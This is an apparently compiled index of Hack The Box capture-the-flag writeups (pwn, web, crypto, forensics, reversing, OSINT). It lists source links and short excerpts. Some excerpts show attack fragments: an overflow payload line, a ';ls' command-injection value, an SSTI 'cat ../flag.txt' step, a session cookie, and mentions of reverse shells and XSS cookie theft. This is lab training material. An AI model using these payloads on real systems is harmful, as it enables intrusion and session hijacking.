  - `After a break, we move on to the pwn category of HTB’s CTF Try Out.`
  - `To run the script: python3 ./wrapper.py`
  - `from pwn import *`
  - `payload = b'A' * 32 + b'B'*8 + b'C'*8`
  - `r.sendline(payload)`

## Hack The Box — Pwn Challenge: Labyrinth Writeup
- Source : `hallenges/README.md` — https://medium.com/@rahulhoysala07/hack-the-box-pwn-challenge-labyrinth-1ee7c0305713
- Techniques indexées : Stack Overflow, Maze Logic
  - `Now, we start the docker environment we are provided with. We’ll typically interact with it using netcat, using the command syntax `nc <ip> <port>` in our Linux.`
  - `Using the command `objdump -d ./labyrinth | grep escape`, we can find the memory address of the `escape_plan`function, which we shall need for our payload.`
  - `So now we’ll prepare a Python exploit script to do our work for us. Here is the script I used:`
  - `Title: Hack The Box — Pwn Challenge: Labyrinth Writeup`
  - `URL Source: https://medium.com/@rahulhoysala07/hack-the-box-pwn-challenge-labyrinth-1ee7c0305713`
  - `Let’s solve the next challenge in HTB CTF Try Out’s binary exploitation (pwn) category: Labyrinth.`
  - `from pwn import *`
  - `payload=b'a'*0x30+p64(exe.bss()+0x200)+p64(addr)`

## Hack The Box — Pwn Challenge: Void Writeup
- Source : `hallenges/README.md` — https://medium.com/@rahulhoysala07/hack-the-box-pwn-challenge-void-writeup-cee6bdb6c07d
- Techniques indexées : ret2libc, Stack Pivot
  - `Before we write our exploit script, we need to find the offset between the overflow point and the return address so that we can craft our payload accordingly.`
  - `Now, we’re going to be using an exploit called `ret2dlresolve`. We will use an ROP chain to set up our exploit and abuse the dynamic linking resolution to gain a reverse shell.`
  - `Title: Hack The Box — Pwn Challenge: Void Writeup`
  - `URL Source: https://medium.com/@rahulhoysala07/hack-the-box-pwn-challenge-void-writeup-cee6bdb6c07d`
  - `Welcome to the final challenge in the binex (pwn) category of the HTB CTF Try Out.`
  - `We’ll use gdb to create a pattern of 1024 bytes and run the program.`
  - `Here is the Python script I used:`
  - `from pwn import *`

## Hack The Box — Reversing Challenge: LootStash
- Source : `hallenges/README.md` — https://medium.com/@rahulhoysala07/hack-the-box-reversing-challenge-lootstash-93885622734e
  - `$buffer=New-Object byte[] 4`
  - `$filesignature=[BitConverter]::ToString($buffer) -replace '-',' '`

## Hack The Box — Web Challenge: Labyrinth Linguist Writeup
- Source : `hallenges/README.md` — https://medium.com/@rahulhoysala07/hack-the-box-web-challenge-labyrinth-linguist-a67d5005abe0
- Techniques indexées : Apache Velocity SSTI, CVE-2020-13936
  - `Now, I’ll include a payload which I found [here](https://gosecure.github.io/template-injection-workshop/#6).`
  - `Once we start the docker, we see this website:`
  - `Looks like whatever input you provide is translated to “Voxalith” — the blue text in the middle. Now, let’s go through the challenge files to see where we can exploit this:`
  - `Now, I’m going to use a penetration testing tool for web applications called Burp Suite, which will be highly useful here.`
  - `This is the one we need. I’ll copy paste this into the text parameter, select the whole payload and use Ctrl+U to encode it.`
  - `Like this. Now, we send this payload and see what our response will be.`
  - `As we can see, the `ls` command worked, successfully listing the files on the server. Now, we can replace that with the command `cat ../flag.txt` in the payload to get our flag.`
  - `Overall, this was a moderate challenge. Knowledge of how to exploit CVEs in general is required, along with an understanding of Apache Velocity Engine 1.7.`

## Hack The Box — Web Challenge: TimeKORP Writeup
- Source : `hallenges/README.md` — https://medium.com/@rahulhoysala07/hack-the-box-web-challenge-timekorp-writeup-e03cc2f08d70
- Techniques indexées : PHP Time Injection, Command Injection
  - `Starting the dockup environment to get a look at what we have to pwn. I’m on <IP>, port 46859. Immediately, I see something that just screams “OWASP Top 10 vulnerability”.`
  - `Here’s what happens when our payload is `;ls`:`
  - `Let’s inject that payload into the URL now:`

## Hackerman
- Source : `hallenges/README.md` — https://art0fhack.blogspot.com/2018/08/stego-hackerman-htb.html
- Techniques indexées : Steghide, rockyou Wordlist
  - `you can see Base64 code`

## Hackerman
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/hackerman/
- Techniques indexées : Strings, Basic Steg
  - `If we check the printable strings that are inside the image file, we will see a string that seems to be an MD5 hash (32 hexadecimal digits):`
  - `If we put this hash in`
  - `is the word whose MD5 hash is the one above.`
  - `And we get a string that seems to be encoded in Base64. And there’s the flag:`

## HackTheBox Chase (Forensics Challenge) Writeup
- Source : `hallenges/README.md` — https://0xect0.medium.com/hackthebox-chase-forensics-challenge-writeup-eebf72d6051f
- Techniques indexées : PCAP Analysis, Wireshark
  - `upload.aspx contents`
  - `So the webpage gives an option for the client to chose a file and upload it.`
  - `This is how the webshell looks like when accessed`
  - `Showing nc being executed to get a reverse shell on the webserver`

## HackTheBox Event Horizon (Forensics Challenge) Writeup
- Source : `hallenges/README.md` — https://securitynoodle.medium.com/hackthebox-event-horizon-forensics-challenge-writeup-b32839a3307d

## HackTheBox Export (Forensics Challenge) Writeup
- Source : `hallenges/README.md` — https://0xect0.medium.com/hackthebox-export-forensics-challenge-writeup-1cbb6c0be4fd
- Techniques indexées : Memory Forensics (.raw), Volatility
  - `* [Volatility Cheat Sheet v2.4 by the Volatility Foundation](https://downloads.volatilityfoundation.org/releases/2.4/CheatSheet_v2.4.pdf)`
  - `I went down the the analysis steps in the [SANS Volatility Cheat Sheet v2.0](https://digital-forensics.sans.org/media/volatility-memory-forensics-cheat-sheet.pdf) shown below:`
  - `## Using Volatility within SANS SIFT workstation to do memory forensics`
  - `### What is Volatility?`
  - `Before I go through my method of finding the flag, here are the two volatility cheat sheets that I used:`
  - `* [SANS Memory Forensics Cheat Sheet v2.0](https://digital-forensics.sans.org/media/volatility-memory-forensics-cheat-sheet.pdf)`
  - `Generally, all the Volatility commands will be in the form of:`
  - `Figure 6. Base64 decoding to get the flag`

## HackTheBox RenderQuest
- Source : `hallenges/README.md` — https://medium.com/@tanish.saxena26/hackthebox-renderquest-cf6c493d7b83
- Techniques indexées : Go SSTI, Template Injection
  - `You’ve found a website that lets you input remote templates for rendering. Your task is to exploit this system’s vulnerabilities to access and retrieve a hidden flag. Good luck!`

## HackTheBox: Forensics Challenge, Illumination Walkthrough
- Source : `hallenges/README.md` — https://enaljammaz.medium.com/hackthebox-forensics-challenge-illumination-walkthrough-f6b032b01211
- Techniques indexées : Git History Analysis, Token Recovery
  - `> + “token”: “Replace me with token when in use! Security Risk!”,`
  - `A Junior Developer just switched to a new source control platform. Can you find the secret token?`
  - `so by going to the hidden directory which is .git and reading, I figured out the developer mistake!`
  - `> git show “log”`
  - `> Thanks to contributors, I removed the unique token as it was a security risk. Thanks for reporting responsibly!`
  - `> diff — git a/config.json b/config.json`
  - `> - “token”: “SFR***************”,`
  - `I got the token and decoded and the flag appeared`

## HackTheBox: Misc Challenge, misDIRection Walkthrough
- Source : `hallenges/README.md` — https://enaljammaz.medium.com/hackthebox-misc-challenge-misdirection-walkthrough-4ec8b7c4cac5

## Halloween Invitation
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/halloween-invitation/
- Techniques indexées : Macro Analysis, VBA Malware
  - `olevba 0.60.1 on Python 3.10.8 - http://decalage.info/python/oletools`
  - `contains a lot of strings that are encoded in hexadecimal format. We can take one of them and decode it:`
  - `Notice that the above example was for a single string. In the huge function, there are a lot of strings being concatenated using`
  - `operator (which are equal for concatenating strings in VBA).`
  - `So, we can adapt the above code in Python easily and find the output of the huge function:`
  - `Now we recognize the output as Base64-encode data, so let’s decode it and find the flag:`

## Hash the Filesystem
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/hash-the-filesystem/
  - `and then Python built-in hash function will be applied (in`
  - `We are given a Python source code that asks to sign in and offers some functionalities. This is the main function:`
  - `'Administrator can access the server only via ssh.`
  - `'Your token is: '`
  - `'1. Upload a file.`
  - `'Submit your token, passphrase, and file.`
  - `'Submit your token.`
  - `'Submit your token and passphrase.`

## HauntMart
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/hauntmart/
- Techniques indexées : SSRF, Internal Service Access
  - `We also have the Python source code of the server (Flask).`
  - `function basically checks that the URL does not contain some strings:`
  - `and modify our user account. This is known as Server-Side Request Forgery (SSRF), for more information, check`
  - `Finally, we need to log in again to refresh our session token and we will see the flag on the main page:`

## Headache
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/headache/
  - `Let’s debug a bit using GDB. Once we are prompted to enter the key, we can hit`
  - `So we can assume that it will be the flag. We can do it manually, but it will be better to automate the process using a Python script with`
  - `] Starting local process '/usr/bin/gdb': pid 1677093`
  - `] Stopped process '/usr/bin/gdb' (pid 1677093)`
  - `] Starting local process '/usr/bin/gdb': pid 1709433`
  - `] Stopped process '/usr/bin/gdb' (pid 1709433)`
  - `But it is useless. So, this is going to be a headache… We might notice that the key is not correct outside GDB:`
  - `So, there must be some anti-debugging methods. Let’s try to bypass them. For that, let’s analyze the assembly code that comes at the beginning:`

## Hellhound, Old Bridge, Trick or Deal, Space, Spellbook, Sacred Scrolls: Revenge, Optimistic, PwnShop, CRSid, Finale, Nightmare, Math Door, Control Room, FileStorage, Auth-or-out, echoland, Robot Factory, Bon-nie-appetit, knote
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/pwn/auth-or-out/
- Techniques indexées : Hellhound, Old Bridge, Trick or Deal, Space, Spellbook, Sacred Scrolls: Revenge, Optimistic, PwnShop, CRSid, Finale, Nightmare, Math Door, Control Room, FileStorage, Auth-or-out, echoland, Robot Factory, Bon-nie-appetit, knote
  - `Let’s take a look at the structs on the heap with GDB, so that we can plan the exploit strategy:`
  - `Python script and run the exploit remotely:`
  - `Progress from binary exploitation fundamentals to advanced exploit development in Linux across user space, heap, ARM, kernel, and browser targets.`
  - `Debugging with GDB`
  - `GCC: (Ubuntu 7.5.0-3ubuntu1~18.04) 7.5.0`
  - `/usr/lib/gcc/x86_64-linux-gnu/7/include`
  - `There’s another vulnerability here, which is an Integer Overflow. Notice that we can enter`
  - `because of the overflow. Moreover, after that, the`

## Hidden Path
- Source : `hallenges/README.md` — https://maddevs.io/writeups/hackthebox-hidden-path/
  - `We have a Docker container running on`
  - `containing the source code for that Docker container.`
  - `wkzshi@deadsec:~$ curl <IP>:47045`
  - `Next, I launched my Burp Suite for further investigation.`
  - `I sent one of these requests in Burp Repeater for a detailed investigation, and it appeared quite minimalisti:`
  - `value to that character variable, and it will end up in the list of allowed commands. Let's exploit this hidden vulnerability.`
  - `In my Burp Repeater, I tried several requests with different values, and after some trials, I got this response:`
  - `. RCE is officially found! Now it's just a matter of exposing the flag, and we already know where it is thanks to the source code. The simplest way to do this is by using`

## Hissss
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/hissss/
  - `If we look at the strings of the binary, we will find a lot of references to Python:`
  - `Therefore, this binary is compiled from Python. Usually, the way to extract Python code is using`
  - `is another project to translate Python bytecode into source code.`
  - `I will use a Docker container to avoid installing a lot of stuff:`
  - `/:/htb -it python:3.10 bash`
  - `root@5d6855763cad:/# wget -q https://raw.githubusercontent.com/extremecoders-re/pyinstxtractor/master/pyinstxtractor.py`
  - `root@5d6855763cad:/# git clone https://github.com/zrax/pycdc`
  - `root@5d6855763cad:/htb# python3 /pyinstxtractor.py auth`

## HM74
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/hardware/hm74/
  - `At this point, we can create a Python script that receives samples from the remote instance and prints the matching 4-bit input when a 7-bit chunk appears in the above truth table:`
  - `#!/usr/bin/env python3`

## Homomurphy's Law
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/homomurphys-law/

## Horror Feeds
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/horror-feeds/
- Techniques indexées : SQL Injection, XSS
  - `SQL injection`
  - `Hash function`
  - `We are also given the Python source code of the web application, built in Flask. Since we are dealing with a login form, let’s take a look at the database interaction (`
  - `function is vulnerable to SQL injection, because the`
  - `chmod 600 /entrypoint.sh`
  - `Let’s compute a hash for`
  - `So, the idea is to update the password hash for`
  - `as password. Therefore, we must enter the following payload as username:`

## How The Columns Have Turned
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/how-the-columns-have-turned/
  - `We are given a Python code to encrypt the flag (`

## HTB Cyber Apocalypse 2023: Owning Smart Contracts — Art of Deception
- Source : `hallenges/README.md` — https://medium.com/@nikhilmemane09/htb-cyber-apocalypse-2023-owning-smart-contracts-art-of-deception-f3348897d5c5

## HTBank
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/htbank/
- Techniques indexées : Race Condition, Integer Overflow
  - `If we use Burp Suite to capture our requests, we can see this request to`
  - `Server: Werkzeug/3.0.1 Python/3.11.6`

## Hubbub
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/hubbub/
  - `/tools/avr-gcc/7.3.0-atmel3.6.1-ardu`

## Hunting License
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/hunting-license/
  - `>>> from pwn import xor`
  - `Another approach is use GDB to perform a dynamic analysis on the program. We are going to set breakpoints at`

## hybrid unifier
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/hybrid-unifier/
  - `├── build-docker.sh`
  - `'You need to send the hash of the challenge.'`

## I know Mag1k
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/i-know-mag1k/
  - `Therefore, we must have corrupted something in the cookie. So, the cookie is not random but encrypted.`
  - `Probably we will be performing a Padding Oracle Attack to decrypt the cookie and then encrypt another cookie to access an administration panel.`
  - `, which is Base64-encoded (and URL-encoded:`
  - `Let’s modify the last byte of the cookie:`
  - `Now we can update the cookie in the browser and refresh the page:`
  - `If we create another account with a larger name, we will see that the cookie now contains 56 bytes:`
  - `Now, we will use the following Python function for the padding oracle:`
  - `'Usage: python3`

## I'm gRoot
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/im-groot/
- Techniques indexées : Merkle Tree, Hash Collision
  - `>>> r3 = [h(r2[i] + r2[i + 1]) for i in range(0, len(r2), 2)]`
  - `>>> new_tx = [r2[i] + r2[i + 1] for i in range(0, len(r2), 2)]`
  - `As can be seen, the root hash matches the one shown by the server. And each node is the SHA256 hash of the two child nodes concatenated.`
  - `>>> r2[0] + r2[1]`
  - `We are given the Python source code of a server:`
  - `same root hash.`
  - `Hash: e0ad19eef177ca9b5cbbd38f87147fd1258b7e8562d4c813ef5409b257b09bd6`
  - `Hash: 2754fae551f5d348e4a67ab9fa2b5bccdf1c3f8d082d3e5af9192fb94ef3ed60`

## Iced Tea
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/iced-tea/
- Techniques indexées : TEA Cipher, Block Cipher
  - `We are given the Python source code that encrypts the flag:`
  - `and translate the reference code in C to Python.`

## Image Processing 101
- Source : `hallenges/README.md` — https://forum.hackthebox.com/t/stego-image-processing-101/1940

## Impossible Password
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/impossible-password/
  - `Let’s run the binary in GDB and bypass this check:`
  - `Bypassing with GDB`
  - `GCC: (GNU) 4.8.5 20150623 (Red Hat 4.8.5-11)`

## Infiltration
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/osint/infiltration/
- Techniques indexées : LinkedIn, Instagram Recon

## Infinite Descent
- Source : `hallenges/README.md` — https://github.com/tilznit/htb_crypto_Infinite_Descent
- Techniques indexées : RSA, Continued Fractions
  - `in the input pane. I chose the "from binary" operation. This produced the Base64 output. I then chose the "from Base64" operation and was given the flag in the output pane:`
  - `. You can use the following python to decrypt the ciphertext into message`
  - `# strip the trailing L. The L signifies type = long in python prior to 3.0`

## Infinite Knapsack
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/infinite-knapsack/
  - `We are given the Python source code to encrypt the flag:`
  - `The Python script implements the above encryption as follows:`
  - `#!/usr/bin/env python3`
  - `The above explanation is implemented in Python (importing functions from SageMath):`

## Initialization
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/initialization/
  - `We are given the Python source code to encrypt the flag:`
  - `#!/usr/bin/env python3`
  - `only generates 4 references to the same key (because of how Python works). We can test it easily:`
  - `We can obtain the flag easily with Python:`
  - `>>> from pwn import unhex, xor`

## Inside The Matrix
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/inside-the-matrix/
  - `We are given the source code of the server in Python:`

## Insider
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/insider/

## Insomnia
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/insomnia/
- Techniques indexées : Authentication Bypass, Logic Flaw
  - `Now, we have a valid JWT token:`
  - `Firebase\JWT\`
  - `($payload, $key,`
  - `# Create JWT secret key`
  - `Therefore, we must come up with a JSON payload that allows us to log in as`
  - `As a result, a payload like this will work:`
  - `We only need to put it as a cookie, and we are done:`

## Interception
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/interception/
  - `We are given the Python source code of the server. This is`
  - `#!/usr/bin/env python3`
  - `'Before giving you the token, you must prove me th`
  - `'Here is your token :`
  - `, because it asks for the SHA256 hash of`
  - `method just checks the hash:`
  - `, so there is not issue with the verification process. After that, we are given a token, which is the output of`
  - `This token contains some information about the prime number`

## Intergalactic Post
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/intergalactic-post/
  - `Plus, we must take into account the type of database manager we are trying to exploit. We must exploit a SQLite database.`
  - `Let’s start the Docker instance and try the exploit estrategy locally. We have this form to put an email address:`
  - `is vulnerable to SQL injection:`
  - `is being validated as a proper email address, so we won’t be able to exploit SQLi using`
  - `comes from HTTP request headers, so we can use some of them to introduce our SQLi payload. Namely, we will use`
  - `, we can see that there is the possibility to gain Remote Code Execution in a PHP web application if using SQLite. This is the payload:`
  - `We can intercept the request with Burp Suite and send it to Repeater to modify the request parameters:`
  - `I modified the SQLi payload a bit, but it looks almost the same. Notice that the web server root folder is at`

## Interstellar C2
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/interstellar-c2/
  - `option in Wireshark). Using Python, we can decrypt the payload with the key and IV from the PowerShell script:`
  - `So, let’s take the Base64 payload and decrypt it with AES:`
  - `And all these strings appear in the above payload. So, the program enters in`
  - `Loading Mimikatz`
  - `payload.bin: data`
  - `>>> with open('payload.bin', 'rb') as f:`
  - `From the magic bytes, we see that the decrypted payload is actually a Windows PE, so let’s write it to a file:`
  - `It looks like Base64-encoded data. For the moment, we can save it as a file named`

## IRCware
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/ircware/
  - `Now in Ghidra, we can search for strings like`

## Jenny From The Block
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/jenny-from-the-block/
- Techniques indexées : Hash Length Extension, Block Cipher
  - `We are given this Python source code:`
  - `Therefore, we can decrypt the next block using the SHA256 hash of the previous block, and inductively, decrypt all the blocks like this:`

## jscalc
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/jscalc/
  - `Code injection`
  - `Executing the above payload will show the flag:`

## Juggling facts
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/juggling-facts/
  - `, it seems clear that we must bypass this check:`
  - `so that we bypass the check when trying to see`

## Keep Tryin'
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/keep-tryin/
- Techniques indexées : Email Forensics, MIME Analysis
  - `. And the second one has a Base64-encoded string:`
  - `They look very strange. In fact, the first one contains a Base64-encoded string:`
  - `we discover that the second query was Base64-encoded (URL-safe alphabet) and encrypted with RC4, using`

## KORP Terminal
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/korp-terminal/
- Techniques indexées : SQL Injection, Hashcat
  - `sqlmap identified the following injection point(s) with a total of 136 HTTP(s) requests:`
  - `sqlmap resumed the following injection point(s) from stored session:`
  - `SQL injection`
  - `Password hash cracking`
  - `custom injection marker ('*') found in POST body. Do you want to process it? [Y/n/q] Y`
  - `] testing for SQL injection on (custom) POST parameter '`
  - `So, we get the password hash for user`
  - `Loaded 1 password hash (bcrypt [Blowfish 32/64 X3])`

## Kryptos Support
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/kryptos-support/
- Techniques indexées : XSS, Cookie Stealing
  - `This cookie is a JWT token. The information that holds this token is in the middle part, Base64-encoded. It looks like the user/bot is called`
  - `HTML injection`
  - `Cookie hijacking`
  - `Ncat: Version 7.93 ( https://nmap.org/ncat )`
  - `And indeed, we have the cookie:`
  - `Alright, if we set this cookie in the browser and refresh, we will be logged in as`
  - `'Cookie: session=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6Im1vZGVyYXRvciIsInVpZCI6MTAwLCJpYXQiOjE2NzU4NTMyODl9.WxkaQ_VYa8mZodQ_0TSX0HUbUSr2sT27wFVZYOTNm2U'`

## Lazy Ballot
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/lazy-ballot/
  - `Authentication bypass`
  - `function is vulnerable to NoSQL injection because`
  - `If we take a look at NoSQL injection payloads in`
  - `, we will see that something like the following will allow us to bypass authentication:`
  - `There we have it. Now we can grab the cookie and set it into the browser:`

## Letter Dispair
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/letter-dispair/
- Techniques indexées : XSS, SSRF Chain
  - `Basically, the exploit says to enter this payload as the email:`
  - `CVE-2016-10033`
  - `CVE-2016-10045`
  - `www.exploit-db.com`

## Living with Elegance
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/living-with-elegance/
  - `We are given the following Python script that encrypts the flag:`
  - `] Starting local process 'python3': pid 91076`
  - `] Stopped process 'python3' (pid 91076)`

## Locked Away
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/locked-away/
  - `We are given the Python source code that is being run by the remote instance (`
  - `Basically, we are allowed to run Python code with`
  - `Still, in Python there is a global function called`

## Logger
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/logger/

## looking glass
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/looking-glass/
- Techniques indexées : SSTI, Command Injection
  - `There it is, the server is vulnerable to command injection, which derives in Remote Code Execution (RCE). Let’s find the flag file (`
  - `The problem might be related to command injection, because probably the server does something like this:`

## Lost Modulus
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/lost-modulus/
  - `We are given a short Python code to encrypt the flag, and we are given the ciphertext in hexadecimal:`
  - `#!/usr/bin/python3`
  - `or using Python and`

## Lost Modulus Again
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/lost-modulus-again/
  - `We are given a short Python code to encrypt the flag:`
  - `#!/usr/bin/python3`
  - `are the random 16-byte strings. Also notice that since padding is byte concatenation, we can express it in numerical terms with a multiplication times`

## LoveTok
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/lovetok/
  - `Notice that our payload is inside double quotes, so we can use string interpolation like`
  - `Notice that we cannot use strings (single quotes or double quotes), but we can use some tricks. For instance, we can use`

## Lucky Faucet
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/blockchain/lucky-faucet/
- Techniques indexées : Integer Overflow, Solidity

## LunaCrypt
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/lunacrypt/

## Lure
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/lure/
  - `It looks like the VBA code is trying to execute some payload with PowerShell. The payload seems to be encoded in Base64, let’s decode it:`
  - `olevba 0.60.1 on Python 3.10.10 - http://decalage.info/python/oletools`

## M0rsarchive
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/m0rsarchive/
- Techniques indexées : Morse Code, Nested Archives
  - `. Therefore, we will need to automate it. For instance, we can use Python and`

## Man In The Middle
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/man-in-the-middle/

## MarketDump
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/marketdump/
- Techniques indexées : Network Forensics, Data Leak
  - `, and then they are using an HTTP server with Python to exfiltrate the file.`

## Mayday Mayday
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/mayday-mayday/
  - `We are given the Python source code to encrypt the flag:`

## Milkshake
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/milkshake/
  - `. We can take a look at the printable strings or metadata:`
  - `ExifTool Version Number : 12.42`

## Mind In The Clouds
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/mind-in-the-clouds/
  - `We are given the Python source code of the server that holds the flag:`
  - `is a hash function (SHA256)`

## Mini Line
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/hardware/mini-line/
  - `However, the file type is not recognized. But we can see some strings:`
  - `#!/usr/bin/env python3`
  - `If we run the above Python script, we will get the flag:`

## Missing in Action
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/osint/missing-in-action/
- Techniques indexées : LinkedIn, Twitter, Google Dorks

## Money Flowz
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/osint/money-flowz/
- Techniques indexées : Reddit, Ropsten Ethereum Chain

## Monstrosity
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/osint/monstrosity/
- Techniques indexées : Twitter API, Geolocation
  - `and use a bearer token:`
  - `To analyze all the tweets, let’s move to Python (here you can find an`
  - `, which seems to be a hexadecimal string. Probably, it is the output of an MD5 hash. If so, we can try to find a pre-image in`

## MSS
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/mss/
  - `We are given the Python source code of the server:`
  - `We can program the above procedure in Python:`

## Multipage Recyclings
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/multipage-recyclings/
  - `We are provided with the server source code in Python:`
  - `We can solve the challenge using Python:`
  - `>>> from pwn import unhex, xor`

## Mutation Lab
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/mutation-lab/
- Techniques indexées : CSS Injection, Session Forgery
  - `The only functionality we have is to export the SVG images we see as PNG files. We can capture the request with Burp Suite:`
  - `We will need to use the following payload to read`
  - `'cookie-session'`
  - `'cookie-parser'`

## Neonify
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/neonify/
- Techniques indexées : Ruby SSTI, Regex Bypass
  - `If we do a bit of research, we will discover that we can bypass the RegEx easily using a new line character (encoded as`
  - `Alright, the text has not been blocked. Now we can look for an SSTI payload for Ruby at`
  - `CRLF Injection`
  - `The server applies a validation over the text we want to print as neon. A regular expression (RegEx) is used so that it only accepts numbers, letters and white space (`
  - `in URL encoding). This is also known as CRLF (Carriage Return / Line Feed) injection. Let’s test it:`
  - `). We can use the following payload:`

## NeoVault
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/neovault/
- Techniques indexées : Neo4j Injection, Cypher Injection
  - `. A typical payload to exploit NoSQLi vulnerabilities is to use a filter`
  - `NoSQL injection`

## No Place To Hide
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/no-place-to-hide/
  - `, which is a Python script that extracts bitmap images (`
  - `. To avoid installing all the program suite, we can use Docker:`

## Not that random
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/not-that-random/
  - `We are provided with the server source code in Python:`
  - `"Was the output from my hash or random? (Enter 0 o`
  - `We can do a little proof of concept in Python:`
  - `(msg[strings.`

## Nuclear Sale
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/nuclear-sale/
  - `There is a hint in the second email telling that XOR cipher will be used (“We are very XORry”). Then, we have three hexadecimal strings that might be the result of XOR ciphers.`
  - `And also in Python:`
  - `>>> from pwn import unhex, xor`

## One Step Closer
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/one-step-closer/
  - `We are given a Python code to encrypt the flag, and a Flask application that calls the encryption function:`

## OnlyHacks
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/onlyhacks/
- Techniques indexées : SQL Injection, IDOR
  - `Oh, it worked. Maybe we can leverage this HTML injection into a Cross-Site Scripting (XSS) attack. Notice that we have a session cookie:`
  - `For this, we can use a simple XSS payload and a local Python HTTP server exposed with`
  - `as a payload:`
  - `Now the objective must be to do XSS on Renatta to grab her cookie and hijack her session to see other chats.`
  - `And here we have the cookie!`
  - `Now, we can change our session cookie and access Renatta’s chats:`

## Optimus Prime
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/optimus-prime/

## Oracle Leaks
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/oracle-leaks/
  - `We are given the Python source code of the server:`
  - `, which I used as a base to build the solution script. Although it can also be implemented in Python (like in`
  - `in Python). Actually, I liked the idea and wrote a`
  - `] Starting local process 'python3': pid 78786`
  - `] Stopped process 'python3' (pid 78786)`

## Orbital
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/orbital/
